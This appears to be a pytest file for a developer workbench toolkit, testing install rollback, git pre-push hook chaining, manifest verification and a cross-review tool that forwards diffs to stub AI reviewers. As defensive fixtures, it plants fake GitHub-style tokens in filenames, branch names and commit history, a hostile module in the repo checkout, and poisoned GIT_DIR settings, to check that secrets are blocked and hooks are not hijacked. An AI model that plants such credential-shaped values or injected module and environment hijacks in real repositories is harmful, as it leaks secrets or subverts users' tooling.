 assert _rc0([_lbin(h2,'wb-git-pre-push'),'uninstall','--repo',str(wt1)],env2);assert _wbv38._is_active_managed_pre_push(sh_wt_hd/'pre-push');assert _rc0([_lbin(h2,'wb-git-pre-push'),'uninstall','--repo',str(wt2)],env2);assert not _wbv38._is_our_managed_hook(sh_wt_hd/'pre-push');cr_bin2=_lbin(h2,'cross-review');(p_m/'a.txt').write_text('2\n');_gac(p_m,env2,'c2','a.txt');_stub(h2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** fix a.txt:1\\n'\n");assert _rc0([cr_bin2,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_m),'--diff','origin/main...HEAD','--round','1'],env2);notes38=tmp_path/'n38.md';notes38.write_text('Fixed.\n');_stub(h2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nsleep 0.2\nprintf 'Verdict: ISSUES\\n- **Minor:** nit\\n'\n");pr_a=subprocess.Popen([cr_bin2,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_m),'--diff','origin/main...HEAD','--round','2','--notes',str(notes38)],env=dict(env2,CLAUDE_SESSION_ID='sa'),stdout=subprocess.PIPE,stderr=subprocess.PIPE);pr_b=subprocess.Popen([cr_bin2,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_m),'--diff','origin/main...HEAD','--round','2','--notes',str(notes38)],env=dict(env2,CLAUDE_SESSION_ID='sb'),stdout=subprocess.PIPE,stderr=subprocess.PIPE);assert pr_a.wait(timeout=15) ==0 and pr_b.wait(timeout=15) ==0;st_cr=h2/'.local/share/factorio-workbench/state/cross-review';auth_cnt=sum((1 for nm in('sa.json','sb.json')if json.loads((st_cr/nm).read_text()).get('authorizes_push')is True));assert auth_cnt==1,f'expected exactly 1 concurrent Round-2 consumer to authorize, got {auth_cnt}';assert _rc0([real_git,'-C',str(p_m),'push','origin','main'],env2),'losing duplicate Round-2 overwrote authorizing tree marker!';(p_m/'run.sh').write_text('#!/bin/sh\necho hi\n');os.chmod(p_m/'run.sh',420);sha_r=_hl38.sha256((p_m/'run.sh').read_bytes()).hexdigest();(p_m/'ARCHIVE_MANIFEST.json').write_text(json.dumps({'files': ['run.sh'],'assets': [{'path':'run.sh','sha256':sha_r,'bytes':len((p_m/'run.sh').read_bytes()),'executable':True}]}));_gac(p_m,env2,'bad exec mode','run.sh','ARCHIVE_MANIFEST.json');assert _wbv38.verify_committed_tree_manifests(str(p_m),rev='HEAD',verify_hashes=True)['ok']is False;os.chmod(p_m/'run.sh',493);_gac(p_m,env2,'fix exec mode','run.sh');assert _wbv38.verify_committed_tree_manifests(str(p_m),rev='HEAD',verify_hashes=True,check_disk_hashes=True)['ok']is True;os.chmod(p_m/'run.sh',420);assert _wbv38.verify_committed_tree_manifests(str(p_m),rev='HEAD',verify_hashes=True,check_disk_hashes=True)['ok']is False;pid_f38=tmp_path/'orphan38.pids';slow38=tmp_path/'slow38';_stub(slow38,f'#!/bin/sh\nsleep 30 &\ncpid=$!\necho "$$ $cpid" > {str(pid_f38)!r}\nexit 0\n');_run_t([_lbin(h2,'wb-status')],dict(env2,FACTORIO_BIN=str(slow38),WB_STATUS_BUDGET_MS='35'));assert pid_f38.is_file()
 for opid in(int(x)for x in pid_f38.read_text().split()if x.isdigit()):
  _t38.sleep(0.05);alive_o=True
  try:
   os.kill(opid,0)
   if ') Z ' in Path(f'/proc/{opid}/stat').read_text():alive_o=False
  except(ProcessLookupError,FileNotFoundError):alive_o=False
  assert not alive_o,f'orphan grandchild {opid} survived wb-status!'
 j_dir=tmp_path/'j38';j_dir.mkdir();_wbc38.atomic_write_json(j_dir/'a.json', {'ok':True});assert not list(j_dir.glob('*.tmp'))

def test_round39_codex_final_signoff(tmp_path:Path):
 import hashlib as _hl39,shutil as _sh39,sys as _sys,time as _t39
 for sp39 in(str(REPO),str(REPO/'lib')):
  if sp39 not in _sys.path:_sys.path.insert(0,sp39)
 import wbclean as _wbcl39,wbconf as _wbc39,wbverify as _wbv39;arch_mod=_load_script('arch_r39',REPO/'bin'/'wb-archive-lab');cr_mod=_load_script('cr_r39',REPO/'bin'/'cross-review');real_git=REAL_GIT
 for bnd_idx,kill_mode in((1,'after_old_move'), (2,'after_old_gone')):
  hd1=tmp_path/f'h-disp-{bnd_idx}';ed1=_ec(hd1);dir_bin=hd1/'.local/bin/wb-run';dir_bin.mkdir(parents=True);(dir_bin/'keep.txt').write_text(f'KEEP_{bnd_idx}\n');code_d1=f"import os,shutil,sys;sys.path.insert(0,{str(REPO)!r});import install;orig_rep=os.replace\ndef _hr(s,d,*a,**kw):\n orig_rep(s,d,*a,**kw)\n if str(d).endswith('.old') and 'wb-run' in str(d):\n  if {kill_mode!r}=='after_old_gone': shutil.rmtree(d)\n  os._exit(91)\nos.replace=_hr;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";rk1=subprocess.run(['python3','-c',code_d1],env=ed1,capture_output=True);assert rk1.returncode==91;assert _run_t([str(REPO/'install.sh'),'check'],ed1).returncode!=0;assert dir_bin.is_dir()and(dir_bin/'keep.txt').read_text() ==f'KEEP_{bnd_idx}\n';assert not list((hd1/'.local/bin').glob('*.old'))
 hg2=tmp_path/'h-gh2';hg2.mkdir(parents=True,exist_ok=True);eg2=_ec(hg2);ext_gh=tmp_path/'ext-gh2';ext_gh.mkdir();_stub(ext_gh/'pre-push','#!/bin/sh\necho USER_GLOBAL_EXT_OK\n');(hg2/'.gitconfig').write_text(f'[user]\n\tname = U\n\temail = u@e.com\n[core]\n\thooksPath = {ext_gh}\n');code_g2=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;orig_rep=os.replace\ndef _hr2(s,d,*a,**kw):\n orig_rep(s,d,*a,**kw)\n if str(d)=={str(ext_gh/'pre-push')!r}: os._exit(92)\nos.replace=_hr2;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";rk2=subprocess.run(['python3','-c',code_g2],env=eg2,capture_output=True);assert rk2.returncode==92;assert _wbv39._is_our_managed_pre_push_wrapper(ext_gh/'pre-push');assert _run_t([str(REPO/'install.sh'),'check'],eg2).returncode!=0;assert 'USER_GLOBAL_EXT_OK' in(ext_gh/'pre-push').read_text()and(not(ext_gh/'pre-push.wb-chained').exists())and(not(hg2/'.local/bin/wb-git-pre-push').exists());ht3=tmp_path/'h-wal3';et3=_ec(ht3);(ht3/'.gemini').mkdir(parents=True);(ht3/'.gemini/GEMINI.md').write_text('# Pre-WAL3\n');code_t3=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=lambda p:(os._exit(93) if str(p).endswith('AGENTS.md') else None))";assert subprocess.run(['python3','-c',code_t3],env=et3,capture_output=True).returncode==93;tx3=ht3/'.cache/factorio-workbench/install-tx';wal3=tx3/'journal.jsonl';pend3=tx3/'pending.json';orig_wal_b=wal3.read_bytes();orig_pend_b=pend3.read_bytes();wal3.write_bytes(b'{BAD_INTERIOR_JSON}\n'+orig_wal_b)
 for act3 in(['check'], [], ['uninstall']):assert _run_t([str(REPO/'install.sh'), *act3],et3).returncode!=0;assert pend3.is_file()and wal3.is_file()
 res_cl3=_wbcl39.clean_dev_caches(home_dir=ht3,tmp_dir=tmp_path/'t3',now=_t39.time() +9999);assert pend3.is_file()and wal3.is_file();wal3.write_bytes(orig_wal_b+b'{"op":"post","path":"/torn');assert _run_t([str(REPO/'install.sh'),'check'],et3).returncode!=0;assert(ht3/'.gemini/GEMINI.md').read_text() =='# Pre-WAL3\n' and(not pend3.exists());pend3.write_text('{corrupt-pending-json');_wbcl39.clean_dev_caches(home_dir=ht3,tmp_dir=tmp_path/'t3',now=_t39.time() +9999);assert pend3.is_file()and _run_t([str(REPO/'install.sh'),'check'],et3).returncode!=0 and pend3.is_file()
 if os.geteuid() !=0:
  pend3.write_bytes(orig_pend_b);os.chmod(pend3,0)
  try:
   _wbcl39.clean_dev_caches(home_dir=ht3,tmp_dir=tmp_path/'t3',now=_t39.time() +9999);assert pend3.is_file()and _run_t([str(REPO/'install.sh'),'check'],et3).returncode!=0 and pend3.is_file()
  finally:os.chmod(pend3,384)
 pend3.unlink();hm2=tmp_path/'h-m2';em2=_ec(hm2);pm2=hm2/'code/pm2';pm2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,em2,'init','-q','-b','main',str(pm2));_stub(pm2/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');code_m2=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install,wbconf;orig_aw=wbconf.atomic_write_json\ndef _haw(p,*a,**kw):\n if str(p).endswith('.wb-preserved-hookspath.json'): os._exit(94)\n return orig_aw(p,*a,**kw)\nwbconf.atomic_write_json=_haw;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";assert subprocess.run(['python3','-c',code_m2],env=em2,capture_output=True).returncode==94;assert _run_t([real_git,'-C',str(pm2),'config','--local','--get','core.hooksPath'],em2).returncode==0;assert not(pm2/'.git/hooks/.wb-preserved-hookspath.json').exists();assert _run_t([str(REPO/'install.sh'),'check'],em2).returncode!=0;assert _run_t([real_git,'-C',str(pm2),'config','--local','--get','core.hooksPath'],em2).returncode!=0;assert not(pm2/'.git/hooks/pre-push').exists()and(pm2/'.git/hooks/push-to-checkout').is_file();hs=tmp_path/'h-sh39';es=_ec(hs);_inst_ok(es);bs=tmp_path/'bs39.git';_init_bare(bs,es);ps=hs/'code/ps39';ps.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,es,'init','-q','-b','main',str(ps));_setup_repo_cfg(ps,bs,es);(ps/'a.rs').write_text('pub fn f()->i32{1}\n');_gac(ps,es,'init','.');(ps/'.git/hooks/state.txt').write_text('STALE_V0\n');_stub(ps/'.git/hooks/pre-push','#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 13\nd=$(dirname "$0")\necho ATOMIC_V2 > "$d/.st.tmp" && mv "$d/.st.tmp" "$d/state.txt"\nexit 0\n');assert _rc0([_lbin(hs,'wb-git-pre-push'),'install','--repo',str(ps),'--preserve-local-hooks'],es);assert _rc0([real_git,'-C',str(ps),'push','-u','origin','main'],dict(es,REVIEW_SKIP='seed'));assert(ps/'.git/hooks/state.txt').read_text() =='ATOMIC_V2\n';big_glb=b'glTF\x02\x00\x00\x00'+b'\x00'* (3*1024*1024);(ps/'asset.glb').write_bytes(big_glb);(ps/'a.rs').write_text('pub fn f()->i32{2}\n');_gac(ps,es,'glb+rs','asset.glb','a.rs');glb_oid=subprocess.check_output([real_git,'-C',str(ps),'rev-parse','HEAD:asset.glb'],env=es).decode().strip();st_ok6:dict= {};cls_map=cr_mod._classify_textual_blobs_batch(str(ps), [glb_oid], {'PATH':es['PATH'],'GIT_NO_REPLACE_OBJECTS':'1'},_status_out=st_ok6,max_inline_blob_bytes=65536);assert cls_map.get(glb_oid)is False and st_ok6.get('bytes_read',999999) <=65536;st_to:dict= {};to_map=cr_mod._classify_textual_blobs_batch(str(ps), [glb_oid], {'PATH':'','GIT_NO_REPLACE_OBJECTS':'1'},_status_out=st_to);assert st_to.get('complete')is False and glb_oid not in to_map;_rl,_db,_cd,_bo,_to,t_oid=cr_mod.read_diff_detailed(str(ps),'origin/main...HEAD',allow_tree_bind=True);assert len(t_oid) >=40;orca_d=tmp_path/'orca-slow-bin';orca_d.mkdir();opids=tmp_path/'orca-nested.pids';_stub(orca_d/'orca-ide',f'#!/bin/sh\nif [ "$1" = "--help" ]; then echo "orca worktree agent-context"; exit 0; fi\nsleep 30 &\ncp=$!\necho "$$ $cp" > {str(opids)!r}\nsleep 30\n');_run_t([_lbin(hs,'wb-status')],dict(es,PATH=f"{orca_d}:{es['PATH']}",WB_STATUS_BUDGET_MS='95'));assert opids.is_file()
 for op in(int(x)for x in opids.read_text().split()if x.isdigit()):
  _t39.sleep(0.05);alv=True
  try:
   os.kill(op,0)
   if ') Z ' in Path(f'/proc/{op}/stat').read_text():alv=False
  except(ProcessLookupError,FileNotFoundError):alv=False
  assert not alv,f'nested Orca descendant {op} leaked after outer wb-status deadline!'
 lab5=tmp_path/'lab5';lab5.mkdir();_stub(lab5/'tool.sh','#!/bin/sh\necho hi\n');dst5=hs/'vault/Plans/2026-12-27-lab5';st5=tmp_path/'st5'

 def _strip_stage_exec():
  for sd in Path(st5/'archive-stage').glob('*.wb-stage-*'):
   if(sd/'tool.sh').is_file():os.chmod(sd/'tool.sh',420)
 old_e5=os.environ.copy();os.environ.update({'HOME':str(hs),'VAULT_DIR':str(hs/'vault'),'FACTORIO_WB_STATE':str(st5)})
 try:
  assert arch_mod.main([str(lab5),str(dst5)],_before_publish_hook=_strip_stage_exec) ==2 and(not dst5.exists())
 finally:os.environ.clear();os.environ.update(old_e5)
 t_m1=tmp_path/'tm1';t_m1.mkdir();lm1=t_m1/'strict-lab';lm1.mkdir();_stub(lm1/'go.sh','#!/bin/sh\necho ok\n');env_m1=dict(es,WB_TMP_DIR=str(t_m1),WB_DEEP_LAB_MIN_BYTES='1');arch_m1=hs/'vault/Plans/2026-12-27-strict-lab';assert _rc0([_lbin(hs,'wb-archive-lab'),str(lm1),str(arch_m1)],env_m1);mf_m1=arch_m1/'ARCHIVE_MANIFEST.json';mdoc_m1=json.loads(mf_m1.read_text());mdoc_m1['assets'][0]['executable'] ='yes';mf_m1.write_text(json.dumps(mdoc_m1));assert 'strict-lab' in _run_t([_lbin(hs,'wb-status'),'--deep'],env_m1).stdout;_g(real_git,ps,es,'config','extensions.worktreeConfig','true');w7a=tmp_path/'w7a';ps_oth=tmp_path/'ps-oth7';sh7=tmp_path/'sh7';sh7.mkdir();_stub(sh7/'pre-push','#!/bin/sh\necho ORIG7\n');_g(real_git,ps,es,'worktree','add','-q','-b','b7a',str(w7a),'main');_g(real_git,w7a,es,'config','--worktree','core.hooksPath',str(sh7));assert _rc0([_lbin(hs,'wb-git-pre-push'),'install','--repo',str(w7a)],es);_g(real_git,tmp_path,es,'init','-q','-b','main',str(ps_oth));_g(real_git,ps_oth,es,'config','--local','core.hooksPath',str(sh7));assert _rc0([_lbin(hs,'wb-git-pre-push'),'install','--repo',str(ps_oth)],es);w7a_gd=Path((w7a/'.git').read_text().split('gitdir:',1)[1].strip());ps_oth_parked=tmp_path/'ps-oth7-offline';_sh39.rmtree(w7a);_sh39.rmtree(w7a_gd);os.rename(ps_oth,ps_oth_parked);old_e7=os.environ.copy();os.environ.update({'HOME':str(hs),'FACTORIO_WB_STATE':str(hs/'.local/share/factorio-workbench/state')})
 try:
  raised7=False
  try:
   _wbv39.uninstall_tracked_repo_hooks(cfg={'code_dir':str(hs/'code')})
  except RuntimeError:raised7=True
  assert raised7 and _wbv39._is_active_managed_pre_push(sh7/'pre-push');os.rename(ps_oth_parked,ps_oth);_wbv39.uninstall_tracked_repo_hooks(cfg={'code_dir':str(hs/'code')});assert 'ORIG7' in(sh7/'pre-push').read_text()
 finally:os.environ.clear();os.environ.update(old_e7)

def test_round40_codex_final_signoff(tmp_path:Path):
 import shutil as _sh40,sys as _sys,time as _t40
 for sp40 in(str(REPO),str(REPO/'lib')):
  if sp40 not in _sys.path:_sys.path.insert(0,sp40)
 import install as _inst40,wbverify as _wbv40;arch_mod=_load_script('arch_r40',REPO/'bin'/'wb-archive-lab');cr_mod=_load_script('cr_r40',REPO/'bin'/'cross-review');wbrun_mod=_load_script('wbr_r40',REPO/'bin'/'wb-run');wbs_mod=_load_script('wbs_r40',REPO/'bin'/'wb-status');real_git=REAL_GIT;h1=tmp_path/'h1-40';e1=_ec(h1);_inst_ok(e1);mg_gh=h1/'.local/share/factorio-workbench/git-hooks';assert _run_t([real_git,'config','--file',str(h1/'.gitconfig'),'--get','core.hooksPath'],e1).stdout.strip() ==str(mg_gh)
 for fail_env in({'WB_SIMULATE_INSTALL_FAIL':'mid'}, {'WB_SIMULATE_CHECK_FAIL':'1'}):
  assert _run_t([str(REPO/'install.sh'),'--check-after'],dict(e1, **fail_env)).returncode!=0;assert _run_t([real_git,'config','--file',str(h1/'.gitconfig'),'--get','core.hooksPath'],e1).stdout.strip() ==str(mg_gh);assert _wbv40._is_active_managed_pre_push(mg_gh/'pre-push')
 cr_bin=_lbin(h1,'cross-review');cdx_ran=tmp_path/'cdx-ran.log';agy_ran=tmp_path/'agy-ran.log';_stub(h1/'.local/bin/codex',f'#!/bin/sh\necho 1 >> {str(cdx_ran)!r}\ncat >/dev/null\necho "Verdict: OK"\n');_stub(h1/'.local/bin/agy',f'#!/bin/sh\necho 1 >> {str(agy_ran)!r}\ncat >/dev/null\necho \'{{"event":"result","result":{{"status":"SUCCESS","response":"Verdict: OK"}}}}\'\n');tok40='ghp_'+ ('S'*32);clean_doc=tmp_path/'clean40.md';clean_doc.write_text('# Clean\n');sec_file=tmp_path/f'doc-{tok40}.md';sec_file.write_text('# Clean body\n');sec_notes=tmp_path/f'notes-{tok40}.md';sec_notes.write_text('Clean notes.\n');assert _run_t([cr_bin,'--kind','plan','--goal',f'ship {tok40}','--file',str(clean_doc)],e1).returncode==3;assert _run_t([cr_bin,'--kind','plan','--goal','ship','--file',str(sec_file)],e1).returncode==3
 assert _run_t([cr_bin,'--kind','plan','--goal','ship','--file',str(clean_doc),'--round','2','--notes',str(sec_notes)],e1).returncode==3;b40=tmp_path/'b40.git';_init_bare(b40,e1);p40=h1/'code/p40';p40.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,e1,'init','-q','-b','main',str(p40));_setup_repo_cfg(p40,b40,e1);(p40/'a.rs').write_text('pub fn a(){}\n');_gac(p40,e1,'init','.');_push_seed(p40,e1,'main');_g(real_git,p40,e1,'checkout','-q','-b',f'feat/{tok40}','main');(p40/'a.rs').write_text('pub fn a2(){}\n');_gac(p40,e1,'c2','a.rs');assert _run_t([cr_bin,'--kind','code','--goal','ship','--repo',str(p40),'--diff',f'main...feat/{tok40}'],e1).returncode==3;assert not cdx_ran.exists()and not agy_ran.exists();_g(real_git,p40,e1,'checkout','-q','main');ext_py_hd=tmp_path/'ext-py-hd40';ext_py_hd.mkdir()
 (ext_py_hd/'hook_helper40.py').write_text('VAL = "TRUSTED"\n');(p40/'only_in_repo_evil40.py').write_text('raise RuntimeError("IMPORTED_REPO_CHECKOUT_MODULE")\n');_stub(ext_py_hd/'pre-push','#!/usr/bin/env python3\nimport os, sys, hook_helper40\nassert os.path.basename(sys.argv[0]) == "pre-push"\ntry:\n import only_in_repo_evil40\n sys.exit(44)\nexcept ModuleNotFoundError:\n sys.exit(0)\n');_g(real_git,p40,e1,'config','--local','core.hooksPath',str(ext_py_hd));assert _rc0([_lbin(h1,'wb-git-pre-push'),'install','--repo',str(p40)],e1);assert _rc0([real_git,'-C',str(p40),'push','origin','main'],dict(e1,REVIEW_SKIP='py-syspath'));_g(real_git,p40,e1,'checkout','-q','-b','sec-hist40','main');_g(real_git,p40,e1,'config','diff.noprefix','true')
 (p40/'.gitattributes').write_text('secret.txt -diff\n');(p40/'secret.txt').write_text(f'token={tok40}\n');_gac(p40,e1,'add sec','.gitattributes','secret.txt');(p40/'secret.txt').write_text('redacted\n');_gac(p40,e1,'rm sec','secret.txt');assert _run_t([cr_bin,'--kind','code','--goal','g','--repo',str(p40),'--diff','origin/main...HEAD'],e1).returncode==3;assert cr_mod._is_test_only_relpath('tests/test_unit.py')is True
 for non_test_p in('test_prod_daemon.py','src/test_engine.rs','tests/build.rs','tests/deploy.sh','tests/helper.py'):assert cr_mod._is_test_only_relpath(non_test_p)is False,non_test_p
 _g(real_git,p40,e1,'checkout','-q','main');_g(real_git,p40,e1,'config','--local','--unset','core.hooksPath');_stub(p40/'.git/hooks/pre-push','#!/bin/sh\nexit 0\n');assert _rc0([_lbin(h1,'wb-git-pre-push'),'install','--repo',str(p40),'--preserve-local-hooks'],e1);bak40=p40/'.git/hooks/pre-push.wb-chained';os.chmod(bak40,0o644);assert _run_t([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(p40)],e1).returncode!=0;assert _run_t([real_git,'-C',str(p40),'config','--local','--get','core.hooksPath'],e1).returncode==0;assert _wbv40._is_active_managed_pre_push(p40/'.git/hooks/pre-push');os.chmod(bak40,0o755);assert _rc0([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(p40)],e1);assert _run_t([real_git,'-C',str(p40),'config','--local','--get','core.hooksPath'],e1).returncode!=0
 for step_stop in('after_mark_completed','after_wal_unlink'):
  tx40=tmp_path/f'tx-{step_stop}';tx40.mkdir(parents=True,mode=0o700);(tx40/'pending.json').write_text(json.dumps({'ts':_t40.time(),'home':str(h1.resolve()),'tx_id':'t','rollback_incomplete':True,'snapshot': {'managed': []},'journal': {}}));(tx40/'journal.jsonl').write_text('{"op":"seed","path":"/tmp/x","sha256":"00"}\n');stopped40=False
  try:_inst40._clear_pending_rollback_unlocked(tx40,_step_hook=lambda s: (_ for _ in()).throw(RuntimeError(s))if s==step_stop else None)
  except RuntimeError:stopped40=True
  assert stopped40;old_h40=os.environ.get('HOME');os.environ['HOME'] =str(h1)
  try:assert _inst40._peek_pending_rollback_unlocked(tx40)is None
  finally:
   if old_h40 is None:os.environ.pop('HOME',None)
   else:os.environ['HOME'] =old_h40
  assert not(tx40/'journal.jsonl').exists()and not(tx40/'pending.json').exists()
 assert '.*.wb-stage-*/' in(REPO/'vault-template/.gitignore').read_text()and '.wb-archive-stage/' in(REPO/'vault-template/.gitignore').read_text();t_m6=tmp_path/'tm6';t_m6.mkdir();lm6=t_m6/'unarch-lab';lm6.mkdir();(lm6/'doc.md').write_text('# Lab\n');fake_stage=h1/'vault/Plans/.2026-12-27-unarch-lab.wb-stage-deadbeef';fake_stage.mkdir(parents=True);doc_b=b'# Lab\n';doc_sha=__import__('hashlib').sha256(doc_b).hexdigest();(fake_stage/'doc.md').write_bytes(doc_b);(fake_stage/'ARCHIVE_MANIFEST.json').write_text(json.dumps({'files': ['doc.md'],'assets': [{'path':'doc.md','sha256':doc_sha,'bytes':len(doc_b),'executable':False}]}));st_m6=_run_t([_lbin(h1,'wb-status'),'--deep'],dict(e1,WB_TMP_DIR=str(t_m6),WB_DEEP_LAB_MIN_BYTES='1'));assert 'unarch-lab' in st_m6.stdout;dup_json='{"event":"selected_adapter","name":"NVIDIA RTX","backend":"Vulkan","device_type":"Cpu","device_type":"DiscreteGpu"}'
 valid_ln='INFO bevy_render::renderer: AdapterInfo { name: "NVIDIA RTX", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }';recs_dup=wbrun_mod.extract_selected_adapter_records(dup_json+'\n'+valid_ln);assert wbrun_mod.verify_adapter_records('bevy-vulkan',recs_dup)[0]is False;recs_mal=wbrun_mod.extract_selected_adapter_records('{"event":"selected_adapter","name":broken}\n'+valid_ln);assert wbrun_mod.verify_adapter_records('bevy-vulkan',recs_mal)[0]is False;slow_p=tmp_path/'slow6';_stub(slow_p,'#!/bin/sh\nsleep 30\n');t_p0=_t40.perf_counter();wbs_mod._run_daemon_tasks({i: (lambda:wbs_mod._run_tracked_probe([str(slow_p)],timeout=5.0))for i in range(6)},timeout_s=0.05,max_workers=6);assert(_t40.perf_counter() -t_p0) <0.25

def test_round41_codex_final_signoff(tmp_path:Path):
 import shutil as _sh41,sys as _sys,time as _t41
 for sp41 in(str(REPO),str(REPO/'lib')):
  if sp41 not in _sys.path:_sys.path.insert(0,sp41)
 import wbverify as _wbv41;arch_mod=_load_script('arch_r41',REPO/'bin'/'wb-archive-lab');wbrun_mod=_load_script('wbr_r41',REPO/'bin'/'wb-run');wbs_mod=_load_script('wbs_r41',REPO/'bin'/'wb-status');real_git=REAL_GIT;ext_sk=tmp_path/'ext-shared-skills';(ext_sk/'cross-review').mkdir(parents=True);(ext_sk/'cross-review/SKILL.md').write_text('EXTERNAL_UNTOUCHED\n');orig_ext_ino= (ext_sk/'cross-review/SKILL.md').lstat().st_ino;h_sym=tmp_path/'h-sym41';(h_sym/'.agents').mkdir(parents=True);(h_sym/'.agents/skills').symlink_to(ext_sk);assert _run_t([str(REPO/'install.sh')],_ec(h_sym)).returncode!=0;assert _run_t([str(REPO/'install.sh'),'--dry-run'],_ec(h_sym)).returncode!=0;assert(ext_sk/'cross-review/SKILL.md').read_text() =='EXTERNAL_UNTOUCHED\n' and(ext_sk/'cross-review/SKILL.md').lstat().st_ino==orig_ext_ino
 h2=tmp_path/'h2-41';e2=_ec(h2);_inst_ok(e2);mg_gh2=h2/'.local/share/factorio-workbench/git-hooks';_sh41.rmtree(mg_gh2);assert _run_t([str(REPO/'install.sh')],dict(e2,WB_SIMULATE_INSTALL_FAIL='mid')).returncode!=0;assert _run_t([real_git,'config','--file',str(h2/'.gitconfig'),'--get','core.hooksPath'],e2).stdout.strip() ==str(mg_gh2);valid_hw='INFO bevy_render::renderer: AdapterInfo { name: "NVIDIA RTX", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }';recs_tr=wbrun_mod.extract_selected_adapter_records('{"event":"selected_adapter","name":"llvmpipe"\n'+valid_hw);assert wbrun_mod.verify_adapter_records('bevy-vulkan',recs_tr)[0]is False;h4a=tmp_path/'h4a-41';e4a=_ec(h4a);_inst_ok(e4a);p4a=h4a/'code/p4a';_g(real_git,tmp_path,e4a,'init','-q','-b','main',str(p4a));assert _rc0([_lbin(h4a,'wb-git-pre-push'),'uninstall','--repo',str(p4a),'--global'],e4a)
 assert _run_t([real_git,'config','--file',str(h4a/'.gitconfig'),'--get','core.hooksPath'],e4a).returncode!=0;assert not(h4a/'.local/share/factorio-workbench/git-hooks/pre-push').exists();h4b=tmp_path/'h4b-41';e4b=_ec(h4b);cgh4b=tmp_path/'custom-gh4b';cgh4b.mkdir();_stub(cgh4b/'pre-push','#!/bin/sh\necho CUSTOM_GLOBAL_4B\n');h4b.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,e4b,'config','--file',str(h4b/'.gitconfig'),'core.hooksPath',str(cgh4b));_inst_ok(e4b);assert _wbv41._is_active_managed_pre_push(cgh4b/'pre-push');p4b=h4b/'code/p4b';_g(real_git,tmp_path,e4b,'init','-q','-b','main',str(p4b));assert _rc0([_lbin(h4b,'wb-git-pre-push'),'uninstall','--repo',str(p4b),'--global'],e4b);assert 'CUSTOM_GLOBAL_4B' in(cgh4b/'pre-push').read_text();assert _run_t([real_git,'config','--file',str(h4b/'.gitconfig'),'--get','core.hooksPath'],e4b).stdout.strip() ==str(cgh4b)
 _inst_ok(e4a);_stub_cdx_ok(h4a);b5=tmp_path/'b5-41.git';_init_bare(b5,e4a);rc5=h4a/'code/rc5';rp5=h4a/'code/rp5'
 for rx,txt in((rc5,'pub fn clean(){}\n'), (rp5,'pub fn poison(){}\n')):_g(real_git,tmp_path,e4a,'init','-q','-b','main',str(rx));_setup_repo_cfg(rx,b5,e4a);(rx/'lib.rs').write_text(txt);_gac(rx,e4a,'c1','.')
 _push_seed(rc5,e4a,'main');(rc5/'lib.rs').write_text('pub fn clean2(){}\n');_gac(rc5,e4a,'c2','lib.rs');tok41='ghp_'+ ('P'*32);(rp5/'lib.rs').write_text(f'// {tok41}\n');_gac(rp5,e4a,'p2','lib.rs');env_git_poison=dict(e4a,GIT_DIR=str(rp5/'.git'),GIT_WORK_TREE=str(rp5),GIT_COMMON_DIR=str(rp5/'.git'),GIT_INDEX_FILE=str(rp5/'.git/index'));assert _rc0([_lbin(h4a,'cross-review'),'--reviewer','codex','--kind','code','--goal','g','--repo',str(rc5),'--diff','origin/main...HEAD'],env_git_poison);assert _rc0([real_git,'-C',str(rc5),'push','origin','main'],e4a);h6=tmp_path/'h6-41';e6=_ec(h6);sc_bin=tmp_path/'sc-bin41';sc_bin.mkdir();sc_state=tmp_path/'sc-st41';sc_state.mkdir()
 _stub(sc_bin/'systemctl',f"#!/usr/bin/env python3\nimport os, sys, pathlib\nst = pathlib.Path({str(sc_state)!r})\nargs = [a for a in sys.argv[1:] if a != '--user']\ncmd = args[0] if args else ''\nunits = args[1:]\nif os.environ.get('FAIL_SC_ROLLBACK') == '1' and cmd in ('disable', 'stop'): sys.exit(1)\nif cmd in ('is-enabled', 'is-active'): sys.exit(0 if (st / f'{{units[0]}}.{{cmd}}').exists() else 1)\nif cmd == 'enable':\n for u in units:\n  (st / f'{{u}}.is-enabled').write_text('1')\n  if '--now' in units or '--now' in sys.argv: (st / f'{{u}}.is-active').write_text('1')\nif cmd == 'disable':\n for u in units: (st / f'{{u}}.is-enabled').unlink(missing_ok=True)\nif cmd == 'start':\n for u in units: (st / f'{{u}}.is-active').write_text('1')\nif cmd == 'stop':\n for u in units: (st / f'{{u}}.is-active').unlink(missing_ok=True)\nsys.exit(0)\n")
